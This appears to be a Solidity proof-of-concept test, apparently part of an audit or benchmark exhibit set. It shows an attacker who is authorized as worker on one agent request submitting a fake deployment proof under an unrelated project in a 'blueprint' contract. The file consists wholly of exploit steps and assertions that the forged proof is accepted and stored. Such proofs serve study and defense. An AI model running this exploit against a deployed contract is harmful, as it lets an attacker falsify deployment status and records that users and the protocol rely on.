// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_23_L06_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address user = makeAddr("user");
    bytes32 projA = bytes32(uint256(1));
    bytes32 projB = bytes32(uint256(2));
    string proposal = "ipfs://proposal";
    string url = "https://app.crestal.network";

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(user, 1000e18);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();

        // User creates agent for project A, paying 100e18, with attacker as private worker
        vm.startPrank(user);
        bytes32 reqA = blueprint.createAgentWithToken(projA, proposal, attacker, url, address(mockToken));
        // User separately creates project B with a normal deployment request
        blueprint.createProjectIDAndDeploymentRequest(projB, proposal, url);
        vm.stopPrank();

        _attacker(attacker);
        _victim(user);
        _protocol(address(blueprint));

        // Attacker (authorized worker for reqA) submits proof under unrelated project B
        vm.startPrank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.submitProofOfDeployment.selector, projB, reqA, "fake-proof-base64"
            )
        );
        vm.stopPrank();

        assertTrue(ok, "mismatched proof submission reverted - no vuln");
        // Harmful outcome: reqA marked GeneratedProof and proof stored under wrong project association
        (uint8 status,) = blueprint.requestDeploymentStatus(reqA);
        assertEq(uint256(status), 5, "status not GeneratedProof"); // Status.GeneratedProof = 5
        assertEq(blueprint.getDeploymentProof(reqA), "fake-proof-base64", "proof not stored");
    }
}
